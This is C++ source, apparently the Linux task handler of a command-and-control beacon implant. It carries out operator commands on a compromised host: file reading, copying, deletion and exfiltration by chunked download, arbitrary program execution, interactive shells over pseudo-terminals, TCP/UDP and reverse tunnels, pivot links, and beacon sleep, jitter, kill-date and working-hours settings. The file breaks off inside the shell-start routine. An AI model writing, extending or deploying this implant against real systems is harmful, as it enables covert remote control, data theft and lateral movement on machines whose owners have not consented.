#include "Commander.h"
#include "Connector.h"
#include "utils.h"

#include <fcntl.h>
#include <unistd.h>
#include <dirent.h>
#include <signal.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <pwd.h>
#include <grp.h>
#include <limits.h>

extern Connector* g_Connector;

static int OpenPseudoTerminal(int* masterFd, int* slaveFd)
{
	if (!masterFd || !slaveFd)
		return -1;

	*masterFd = -1;
	*slaveFd = -1;

	int master = posix_openpt(O_RDWR | O_NOCTTY);
	if (master < 0)
		return -1;

	if (grantpt(master) != 0 || unlockpt(master) != 0) {
		close(master);
		return -1;
	}

	char* slaveName = ptsname(master);
	if (!slaveName) {
		close(master);
		return -1;
	}

	int slave = open(slaveName, O_RDWR | O_NOCTTY);
	if (slave < 0) {
		close(master);
		return -1;
	}

	*masterFd = master;
	*slaveFd = slave;
	return 0;
}

static void PackUnixFileListingEntry(Packer* outPacker, BOOL isDir, const struct stat* st, CHAR* filename)
{
	if (!outPacker || !st || !filename)
		return;

	CHAR userBuf[32] = { 0 };
	CHAR groupBuf[32] = { 0 };

	struct passwd* pwd = getpwuid(st->st_uid);
	struct group* grp = getgrgid(st->st_gid);

	if (pwd && pwd->pw_name)
		snprintf(userBuf, sizeof(userBuf), "%s", pwd->pw_name);
	else
		snprintf(userBuf, sizeof(userBuf), "%u", (unsigned int)st->st_uid);

	if (grp && grp->gr_name)
		snprintf(groupBuf, sizeof(groupBuf), "%s", grp->gr_name);
	else
		snprintf(groupBuf, sizeof(groupBuf), "%u", (unsigned int)st->st_gid);

	outPacker->Pack8(isDir);
	outPacker->Pack64((ULONG64)st->st_size);
	outPacker->Pack32((ULONG)st->st_mode);
	outPacker->Pack32((ULONG)st->st_mtime);
	outPacker->PackStringA(userBuf);
	outPacker->PackStringA(groupBuf);
	outPacker->PackStringA(filename);
}

void* Commander::operator new(size_t sz)
{
	void* p = MemAllocLocal(sz);
	return p;
}

void Commander::operator delete(void* p) noexcept
{
	MemFreeLocal(&p, sizeof(Commander));
}

Commander::Commander(Agent* a)
{
	this->agent = a;
}

void Commander::ProcessCommandTasks(BYTE* recv, ULONG recvSize, Packer* outPacker)
{
	if (recvSize < 8)
		return;

	Packer* inPacker = new Packer(recv, recvSize);

	ULONG packerSize = inPacker->Unpack32();
	if (packerSize > recvSize - 4) {
		delete inPacker;
		return;
	}

	while ( inPacker->datasize() < packerSize + 4 )
	{
		ULONG CommandId = inPacker->Unpack32();
		switch ( CommandId )
		{
		case COMMAND_CAT:
			this->CmdCat(CommandId, inPacker, outPacker); break;

		case COMMAND_CD:
			this->CmdCd(CommandId, inPacker, outPacker); break;

		case COMMAND_CP:
			this->CmdCp(CommandId, inPacker, outPacker); break;

		case COMMAND_DOWNLOAD:
			this->CmdDownload(CommandId, inPacker, outPacker); break;

		case COMMAND_DOWNLOAD_STATE:
			this->CmdDownloadState(CommandId, inPacker, outPacker); break;

		case COMMAND_GETUID:
			this->CmdGetUid(CommandId, inPacker, outPacker); break;

		case COMMAND_HELLOWORLD:
			this->CmdHelloWorld(CommandId, inPacker, outPacker); break;

		case COMMAND_ROTATEKEY:
			this->CmdRotateKey(CommandId, inPacker, outPacker); break;

		case COMMAND_BC_HOSTS:
			this->CmdBeaconConfigHosts(CommandId, inPacker, outPacker); break;

		case COMMAND_JOBS_LIST:
			this->CmdJobsList(CommandId, inPacker, outPacker); break;

		case COMMAND_JOBS_KILL:
			this->CmdJobsKill(CommandId, inPacker, outPacker); break;

		case COMMAND_LINK:
			this->CmdLink(CommandId, inPacker, outPacker); break;

		case COMMAND_LS:
			this->CmdLs(CommandId, inPacker, outPacker); break;

		case COMMAND_MV:
			this->CmdMv(CommandId, inPacker, outPacker); break;

		case COMMAND_MKDIR:
			this->CmdMkdir(CommandId, inPacker, outPacker); break;

		case COMMAND_PIVOT_EXEC:
			this->CmdPivotExec(CommandId, inPacker, outPacker); break;

		case COMMAND_PROFILE:
			this->CmdProfile(CommandId, inPacker, outPacker); break;

		case COMMAND_PS_LIST:
			this->CmdPsList(CommandId, inPacker, outPacker); break;

		case COMMAND_PS_KILL:
			this->CmdPsKill(CommandId, inPacker, outPacker); break;

		case COMMAND_PS_RUN:
			this->CmdPsRun(CommandId, inPacker, outPacker); break;

		case COMMAND_PWD:
			this->CmdPwd(CommandId, inPacker, outPacker); break;

		case COMMAND_RM:
			this->CmdRm(CommandId, inPacker, outPacker); break;

		case COMMAND_SHELL_START:
			this->CmdShellStart(CommandId, inPacker, outPacker); break;

		case COMMAND_SHELL_WRITE:
			this->CmdShellWrite(CommandId, inPacker, outPacker); break;

		case COMMAND_TERMINATE:
			this->CmdTerminate(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_START_TCP:
			this->CmdTunnelMsgConnectTCP(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_START_UDP:
			this->CmdTunnelMsgConnectUDP(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_WRITE_TCP:
			this->CmdTunnelMsgWriteTCP(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_WRITE_UDP:
			this->CmdTunnelMsgWriteUDP(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_PAUSE:
			this->CmdTunnelMsgPause(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_RESUME:
			this->CmdTunnelMsgResume(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_CLOSE:
			this->CmdTunnelMsgClose(CommandId, inPacker, outPacker); break;

		case COMMAND_TUNNEL_REVERSE:
			this->CmdTunnelMsgReverse(CommandId, inPacker, outPacker); break;

		case COMMAND_UNLINK:
			this->CmdUnlink(CommandId, inPacker, outPacker); break;

		case COMMAND_UPLOAD:
			this->CmdUpload(CommandId, inPacker, outPacker); break;

		case COMMAND_SAVEMEMORY:
			this->CmdSaveMemory(CommandId, inPacker, outPacker); break;

		default: break;
		}
	}
	if (inPacker)
		delete inPacker;
}

void Commander::CmdCat(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*)inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int fd = open(path, O_RDONLY);
	if (fd < 0) {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
		return;
	}

	DWORD contentSize = 2048;
	DWORD readed = 0;
	PVOID content = MemAllocLocal(contentSize);

	ssize_t r = read(fd, content, contentSize);
	if (r >= 0) {
		readed = (DWORD)r;
		outPacker->Pack32(commandId);
		outPacker->PackBytes((PBYTE)path, pathSize);
		outPacker->PackBytes((PBYTE)content, readed);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}

	close(fd);

	if (content)
		MemFreeLocal(&content, contentSize);
}

void Commander::CmdCd(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*) inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int result = chdir(path);
	if (result == 0) {
		CHAR  currentPath[MAX_PATH] = { 0 };
		if (getcwd(currentPath, MAX_PATH)) {
			ULONG currentPathSize = StrLenA(currentPath);
			outPacker->Pack32(commandId);
			outPacker->PackBytes((PBYTE)currentPath, currentPathSize);
		}
		else {
			outPacker->Pack32(COMMAND_ERROR);
			outPacker->Pack32(errno);
		}
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdCp(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG srcSize = 0;
	CHAR* src     = (CHAR*) inPacker->UnpackBytes(&srcSize);
	ULONG dstSize = 0;
	CHAR* dst     = (CHAR*) inPacker->UnpackBytes(&dstSize);
	ULONG taskId  = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int srcFd = open(src, O_RDONLY);
	if (srcFd < 0) {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
		return;
	}

	int dstFd = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (dstFd < 0) {
		int err = errno;
		close(srcFd);
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(err);
		return;
	}

	BOOL success = TRUE;
	BYTE buf[4096];
	ssize_t nread;
	while ((nread = read(srcFd, buf, sizeof(buf))) > 0) {
		ssize_t written = 0;
		while (written < nread) {
			ssize_t w = write(dstFd, buf + written, nread - written);
			if (w < 0) {
				success = FALSE;
				break;
			}
			written += w;
		}
		if (!success)
			break;
	}
	if (nread < 0)
		success = FALSE;

	int err = errno;
	close(srcFd);
	close(dstFd);

	if (success) {
		outPacker->Pack32(commandId);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(err);
	}
}

void Commander::CmdDownload(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG filenameSize = 0;
	CHAR* filename     = (CHAR*) inPacker->UnpackBytes(&filenameSize);
	ULONG taskId       = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int fd = open(filename, O_RDONLY);
	if (fd < 0) {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
	else {
		CHAR fullPath[MAX_PATH] = { 0 };
		CHAR* resolved = realpath(filename, fullPath);
		ULONG pathSize = 0;
		if (resolved)
			pathSize = StrLenA(fullPath);

		struct stat st;
		ULONG64 fileSize = 0;
		if (fstat(fd, &st) == 0)
			fileSize = (ULONG64)st.st_size;

		if (pathSize > 0) {
			DownloadData downloadData = this->agent->downloader->CreateDownloadData(taskId, fd, fileSize);
			outPacker->Pack32(COMMAND_DOWNLOAD);
			outPacker->Pack32(downloadData.fileId);
			outPacker->Pack8(DOWNLOAD_START);
			outPacker->Pack64(downloadData.fileSize);
			outPacker->PackBytes((PBYTE)fullPath, pathSize);
		}
		else {
			outPacker->Pack32(COMMAND_ERROR);
			outPacker->Pack32(errno);
			close(fd);
		}
	}
}

void Commander::CmdDownloadState(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG newState = inPacker->Unpack32();
	ULONG fileId   = inPacker->Unpack32();
	ULONG taskId   = inPacker->Unpack32();

	BOOL  found    = false;
	for (int i = 0; i < this->agent->downloader->downloads.size(); i++) {
		if (this->agent->downloader->downloads[i].fileId == fileId) {
			this->agent->downloader->downloads[i].state = newState;
			found = true;
			break;
		}
	}

	outPacker->Pack32(taskId);
	if (found) {
		outPacker->Pack32(COMMAND_DOWNLOAD_STATE);
		outPacker->Pack32(fileId);
		outPacker->Pack8((BYTE)newState);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(2);
	}
}

void Commander::CmdGetUid(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	uid_t uid = getuid();
	uid_t euid = geteuid();
	BOOL elevated = (euid == 0);

	struct passwd* pw = getpwuid(euid);
	if (pw) {
		CHAR hostname[256] = { 0 };
		gethostname(hostname, sizeof(hostname));

		outPacker->Pack32(commandId);
		outPacker->Pack8(elevated);
		outPacker->PackStringA(hostname);
		outPacker->PackStringA(pw->pw_name);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdHelloWorld(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG taskId = inPacker->Unpack32();
	CHAR message[] = "Hello World!";

	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);
	outPacker->PackStringA(message);
}

void Commander::CmdRotateKey(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG taskId = inPacker->Unpack32();
	BYTE newKey[16] = {0};

	outPacker->Pack32(taskId);
	if (!GenerateRandomBytes(newKey, sizeof(newKey)) || !this->agent->PendingSessionKey) {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(87);
		memset(newKey, 0, sizeof(newKey));
		return;
	}

	memset(this->agent->PendingSessionKey, 0, 16);
	memcpy(this->agent->PendingSessionKey, newKey, 16);
	this->agent->HasPendingSessionKey = TRUE;

	outPacker->Pack32(commandId);
	outPacker->PackBytes(newKey, sizeof(newKey));

	memset(newKey, 0, sizeof(newKey));
}

void Commander::CmdBeaconConfigHosts(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG subcommand = inPacker->Unpack32();
	ULONG nameSize = 0;
	CHAR* hostStr = NULL;
	WORD  port = 0;
	ULONG index = 0;

	if (subcommand == 2) {
		index = inPacker->Unpack32();
		hostStr = (CHAR*)inPacker->UnpackBytes(&nameSize);
		port = (WORD)inPacker->Unpack32();
	}
	else if (subcommand == 3 || subcommand == 4 || subcommand == 5) {
		index = inPacker->Unpack32();
	}

	ULONG taskId = inPacker->Unpack32();
	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);
	outPacker->Pack32(subcommand);

	if (!g_Connector) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Hosts command failed: connector is not available\n");
		return;
	}

	if (subcommand == 1) {
		g_Connector->HostsList(outPacker);
	}
	else if (subcommand == 2) {
		g_Connector->HostAdd(index, hostStr, port, outPacker);
	}
	else if (subcommand == 3) {
		g_Connector->HostRemove(index, outPacker);
	}
	else if (subcommand == 4) {
		g_Connector->HostSetMode(index, outPacker);
	}
	else if (subcommand == 5) {
		g_Connector->HostSwitch(index, outPacker);
	}
	else {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Hosts command failed: unknown subcommand\n");
	}
}

void Commander::CmdJobsList(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);

	ULONG count = agent->jober->jobs.size();

	outPacker->Pack32(count);

	for (int i = 0; i < count; i++) {
		ULONG jobId  = agent->jober->jobs[i].jobId;
		WORD jobType = agent->jober->jobs[i].jobType;
		WORD pid     = agent->jober->jobs[i].pidObject;

		outPacker->Pack32(jobId);
		outPacker->Pack16(jobType);
		outPacker->Pack16(pid);
	}
}

void Commander::CmdJobsKill(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG jobId = inPacker->Unpack32();
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);

	BOOL found = FALSE;
	ULONG count = agent->jober->jobs.size();
	for (int i = 0; i < count; i++) {
		if (jobId == agent->jober->jobs[i].jobId) {
			agent->jober->jobs[i].jobState = JOB_STATE_KILLED;
			found = TRUE;
			break;
		}
	}

	outPacker->Pack8(found);
	outPacker->Pack32(jobId);
}

void Commander::CmdLink(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pivotType = inPacker->Unpack32();

	if (pivotType == PIVOT_TYPE_TCP) {
		ULONG addrSize = 0;
		CHAR* addr   = (CHAR*)inPacker->UnpackBytes(&addrSize);
		WORD  port   = inPacker->Unpack32();
		ULONG taskId = inPacker->Unpack32();

		this->agent->pivotter->LinkPivotTCP(taskId, commandId, addr, port, outPacker);
	}
}

void Commander::CmdLs(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*)inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);

	CHAR  fullpath[MAX_PATH] = { 0 };
	CHAR* resolved = realpath(path, fullpath);
	ULONG fullpathSize = 0;

	if (!resolved) {
		outPacker->Pack8(FALSE);
		outPacker->Pack32(errno);
		return;
	}
	fullpathSize = StrLenA(fullpath);

	struct stat pathStat;
	if (stat(fullpath, &pathStat) != 0) {
		outPacker->Pack8(FALSE);
		outPacker->Pack32(errno);
		return;
	}

	BOOL isFile = !S_ISDIR(pathStat.st_mode);

	if (isFile) {
		// Single file listing
		outPacker->Pack8(TRUE);
		outPacker->PackStringA(fullpath);

		outPacker->Pack32(1);

		// Extract filename from fullpath
		CHAR* fname = fullpath;
		for (ULONG i = 0; i < fullpathSize; i++) {
			if (fullpath[i] == '/')
				fname = fullpath + i + 1;
		}

		PackUnixFileListingEntry(outPacker, FALSE, &pathStat, fname);
	}
	else {
		// Directory listing
		DIR* dir = opendir(fullpath);
		if (!dir) {
			outPacker->Pack8(FALSE);
			outPacker->Pack32(errno);
			return;
		}

		outPacker->Pack8(TRUE);
		outPacker->PackStringA(fullpath);

		ULONG count = 0;
		ULONG indexCount = outPacker->datasize();
		outPacker->Pack32(0);

		struct dirent* entry;
		while ((entry = readdir(dir)) != NULL) {
			// Skip . and ..
			if (StrLenA(entry->d_name) == 1 && entry->d_name[0] == '.')
				continue;
			if (StrLenA(entry->d_name) == 2 && entry->d_name[0] == '.' && entry->d_name[1] == '.')
				continue;

			CHAR entryPath[MAX_PATH] = { 0 };
			snprintf(entryPath, MAX_PATH, "%s/%s", fullpath, entry->d_name);

			struct stat entryStat;
			if (stat(entryPath, &entryStat) != 0)
				continue;

			BOOL isDir = S_ISDIR(entryStat.st_mode);
			PackUnixFileListingEntry(outPacker, isDir, &entryStat, entry->d_name);

			count++;
		}
		closedir(dir);
		outPacker->Set32(indexCount, count);
	}
}

void Commander::CmdMkdir(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*)inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int result = mkdir(path, 0755);
	if (result == 0) {
		outPacker->Pack32(commandId);
		outPacker->PackBytes((PBYTE)path, pathSize);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdMv(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG srcSize = 0;
	CHAR* src     = (CHAR*)inPacker->UnpackBytes(&srcSize);
	ULONG dstSize = 0;
	CHAR* dst     = (CHAR*)inPacker->UnpackBytes(&dstSize);
	ULONG taskId  = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int result = rename(src, dst);
	if (result == 0) {
		outPacker->Pack32(commandId);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdPivotExec(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pivotId  = inPacker->Unpack32();
	ULONG dataSize = 0;
	BYTE* data     = inPacker->UnpackBytes(&dataSize);
	ULONG taskId   = inPacker->Unpack32();

	this->agent->pivotter->WritePivot(pivotId, data, dataSize);
}

void Commander::CmdProfile(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG subcommand = inPacker->Unpack32();

	if (subcommand == 1) { // sleep time
		ULONG sleep  = inPacker->Unpack32();
		ULONG jitter = inPacker->Unpack32();
		ULONG taskId = inPacker->Unpack32();

		agent->config->sleep_delay  = sleep;
		agent->config->jitter_delay = jitter;

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->config->sleep_delay);
		outPacker->Pack32(agent->config->jitter_delay);
	}
	else if (subcommand == 2) { // download chunks size
		ULONG size   = inPacker->Unpack32();
		ULONG taskId = inPacker->Unpack32();

		agent->downloader->chunkSize = size;

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->downloader->chunkSize);
	}
	else if (subcommand == 3) { // killdate
		ULONG kill_date = inPacker->Unpack32();
		ULONG taskId    = inPacker->Unpack32();

		agent->config->kill_date = kill_date;

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->config->kill_date);
	}
	else if (subcommand == 4) { // workingtime
		ULONG workingtime = inPacker->Unpack32();
		ULONG taskId      = inPacker->Unpack32();

		agent->config->working_time = workingtime;

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->config->working_time);
	}
#if defined(BEACON_OPENMALLEABLEDNS)
	else if (subcommand == 5) { // burst set
		ULONG burstEnabled = inPacker->Unpack32();
		ULONG burstSleep   = inPacker->Unpack32();
		ULONG burstJitter  = inPacker->Unpack32();
		ULONG taskId       = inPacker->Unpack32();

		agent->config->profile.burst_enabled = burstEnabled;
		agent->config->profile.burst_sleep   = burstSleep;
		agent->config->profile.burst_jitter  = burstJitter;

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->config->profile.burst_enabled);
		outPacker->Pack32(agent->config->profile.burst_sleep);
		outPacker->Pack32(agent->config->profile.burst_jitter);
	}
	else if (subcommand == 6) { // burst show
		ULONG taskId = inPacker->Unpack32();

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_PROFILE);
		outPacker->Pack32(subcommand);
		outPacker->Pack32(agent->config->profile.burst_enabled);
		outPacker->Pack32(agent->config->profile.burst_sleep);
		outPacker->Pack32(agent->config->profile.burst_jitter);
	}
#endif
}

void Commander::CmdPsList(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);
	outPacker->Pack32(commandId);

	DIR* procDir = opendir("/proc");
	if (!procDir) {
		outPacker->Pack8(FALSE);
		outPacker->Pack32(errno);
		return;
	}

	outPacker->Pack8(TRUE);
	ULONG count = 0;
	ULONG indexCount = outPacker->datasize();
	outPacker->Pack32(0);

	struct dirent* entry;
	while ((entry = readdir(procDir)) != NULL) {
		// Only process numeric directories (PIDs)
		BOOL isNumeric = TRUE;
		for (int i = 0; entry->d_name[i] != '\0'; i++) {
			if (entry->d_name[i] < '0' || entry->d_name[i] > '9') {
				isNumeric = FALSE;
				break;
			}
		}
		if (!isNumeric)
			continue;

		ULONG pid = 0;
		for (int i = 0; entry->d_name[i] != '\0'; i++)
			pid = pid * 10 + (entry->d_name[i] - '0');

		CHAR statusPath[256] = { 0 };
		snprintf(statusPath, sizeof(statusPath), "/proc/%s/status", entry->d_name);

		int fd = open(statusPath, O_RDONLY);
		if (fd < 0)
			continue;

		CHAR statusBuf[2048] = { 0 };
		ssize_t nread = read(fd, statusBuf, sizeof(statusBuf) - 1);
		close(fd);

		if (nread <= 0)
			continue;
		statusBuf[nread] = '\0';

		// Parse process name from "Name:\t..."
		CHAR processName[256] = { 0 };
		ULONG ppid = 0;
		ULONG procUid = 0;

		CHAR* line = statusBuf;
		while (line && *line) {
			if (StrNCmpA(line, (CHAR*)"Name:\t", 6) == 0) {
				CHAR* val = line + 6;
				int j = 0;
				while (val[j] && val[j] != '\n' && j < 255) {
					processName[j] = val[j];
					j++;
				}
				processName[j] = '\0';
			}
			else if (StrNCmpA(line, (CHAR*)"PPid:\t", 6) == 0) {
				CHAR* val = line + 6;
				ppid = 0;
				while (*val >= '0' && *val <= '9') {
					ppid = ppid * 10 + (*val - '0');
					val++;
				}
			}
			else if (StrNCmpA(line, (CHAR*)"Uid:\t", 5) == 0) {
				CHAR* val = line + 5;
				procUid = 0;
				while (*val >= '0' && *val <= '9') {
					procUid = procUid * 10 + (*val - '0');
					val++;
				}
			}

			// Advance to next line
			CHAR* nl = StrChrA(line, '\n');
			if (nl)
				line = nl + 1;
			else
				break;
		}

		if (processName[0] == '\0')
			continue;

		BOOL elevated = (procUid == 0);

		// Get username for the process uid
		CHAR username[256] = { 0 };
		struct passwd* pw = getpwuid(procUid);
		if (pw && pw->pw_name) {
			int k = 0;
			while (pw->pw_name[k] && k < 255) {
				username[k] = pw->pw_name[k];
				k++;
			}
			username[k] = '\0';
		}

		CHAR tty[64] = { 0 };

		outPacker->Pack16((WORD)pid);
		outPacker->Pack16((WORD)ppid);
		outPacker->PackStringA(tty);
		outPacker->Pack8(elevated);
		outPacker->PackStringA(username);
		outPacker->PackStringA(processName);

		count++;
	}
	closedir(procDir);

	outPacker->Set32(indexCount, count);
}

void Commander::CmdPsKill(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG64 pid  = inPacker->Unpack32();
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	int result = kill((pid_t)pid, SIGKILL);
	if (result == 0) {
		outPacker->Pack32(commandId);
		outPacker->Pack32(pid);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdPsRun(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	BOOL  progOutput   = inPacker->Unpack8();
	BOOL  useToken     = inPacker->Unpack8(); // ignored on Linux
	BOOL  progState    = inPacker->Unpack32();
	ULONG progArgsSize = 0;
	CHAR* progArgs     = (CHAR*)inPacker->UnpackBytes(&progArgsSize);
	ULONG taskId       = inPacker->Unpack32();

	int pipeRead  = -1;
	int pipeWrite = -1;
	int pipeFds[2] = { -1, -1 };

	if (progOutput) {
		if (pipe(pipeFds) != 0) {
			outPacker->Pack32(taskId);
			outPacker->Pack32(COMMAND_ERROR);
			outPacker->Pack32(errno);
			return;
		}
		pipeRead  = pipeFds[0];
		pipeWrite = pipeFds[1];
	}

	// Parse progArgs into argv
	// Make a mutable copy for tokenization
	CHAR* argsCopy = (CHAR*)MemAllocLocal(progArgsSize + 1);
	memcpy(argsCopy, progArgs, progArgsSize);
	argsCopy[progArgsSize] = '\0';

	// Count tokens
	int argc = 0;
	CHAR* tmpArgsCopy = (CHAR*)MemAllocLocal(progArgsSize + 1);
	memcpy(tmpArgsCopy, argsCopy, progArgsSize + 1);
	CHAR* tok = StrTokA(tmpArgsCopy, (CHAR*)" ");
	while (tok) {
		argc++;
		tok = StrTokA(NULL, (CHAR*)" ");
	}
	MemFreeLocal((LPVOID*)&tmpArgsCopy, progArgsSize + 1);

	if (argc == 0) {
		if (pipeRead >= 0) close(pipeRead);
		if (pipeWrite >= 0) close(pipeWrite);
		MemFreeLocal((LPVOID*)&argsCopy, progArgsSize + 1);
		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(22); // EINVAL
		return;
	}

	CHAR** argv = (CHAR**)MemAllocLocal((argc + 1) * sizeof(CHAR*));
	int idx = 0;
	tok = StrTokA(argsCopy, (CHAR*)" ");
	while (tok && idx < argc) {
		argv[idx++] = tok;
		tok = StrTokA(NULL, (CHAR*)" ");
	}
	argv[idx] = NULL;

	pid_t childPid = fork();
	if (childPid == 0) {
		// Child process
		if (progOutput) {
			close(pipeRead);
			dup2(pipeWrite, STDOUT_FILENO);
			dup2(pipeWrite, STDERR_FILENO);
			close(pipeWrite);
		}
		else {
			int devnull = open("/dev/null", O_RDWR);
			if (devnull >= 0) {
				dup2(devnull, STDOUT_FILENO);
				dup2(devnull, STDERR_FILENO);
				dup2(devnull, STDIN_FILENO);
				close(devnull);
			}
		}

		setsid();
		execvp(argv[0], argv);
		_exit(127);
	}
	else if (childPid > 0) {
		// Parent process
		if (pipeWrite >= 0) {
			close(pipeWrite);
			pipeWrite = -1;
		}

		JobData job = agent->jober->CreateJobData(taskId, JOB_TYPE_PROCESS, JOB_STATE_RUNNING, childPid, (WORD)childPid, pipeRead, -1);

		outPacker->Pack32(taskId);
		outPacker->Pack32(commandId);
		outPacker->Pack32(job.pidObject);
		outPacker->Pack8(progOutput);
		outPacker->PackBytes((PBYTE)progArgs, progArgsSize);

		if (!progOutput && pipeRead >= 0) {
			close(pipeRead);
			pipeRead = -1;
		}
	}
	else {
		// Fork failed
		if (pipeRead >= 0) {
			close(pipeRead);
			pipeRead = -1;
		}
		if (pipeWrite >= 0) {
			close(pipeWrite);
			pipeWrite = -1;
		}

		outPacker->Pack32(taskId);
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}

	MemFreeLocal((LPVOID*)&argv, (argc + 1) * sizeof(CHAR*));
	MemFreeLocal((LPVOID*)&argsCopy, progArgsSize + 1);
}

void Commander::CmdPwd(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	CHAR  path[MAX_PATH] = { 0 };
	CHAR* result = getcwd(path, MAX_PATH);
	ULONG taskId = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	if (result) {
		ULONG pathSize = StrLenA(path);
		outPacker->Pack32(commandId);
		outPacker->PackBytes((PBYTE)path, pathSize);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdRm(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*)inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	struct stat st;
	int statResult = stat(path, &st);

	BOOL result = FALSE;
	BOOL directory = (statResult == 0 && S_ISDIR(st.st_mode));

	if (directory)
		result = (rmdir(path) == 0);
	else
		result = (unlink(path) == 0);

	if (result) {
		outPacker->Pack32(commandId);
		outPacker->Pack8(directory);
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdShellStart(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG shellId = inPacker->Unpack32();
	ULONG progArgsSize = 0;
	CHAR* progArgs = (CHAR*)inPacker->UnpackBytes(&progArgsSize);
	ULONG taskId = inPacker->Unpack32();

	int ptyMaster = -1;
	int ptySlave  = -1;
	if (OpenPseudoTerminal(&ptyMaster, &ptySlave) != 0) {
		outPacker->Pack32(shellId);
		outPacker->Pack32(COMMAND_JOB);
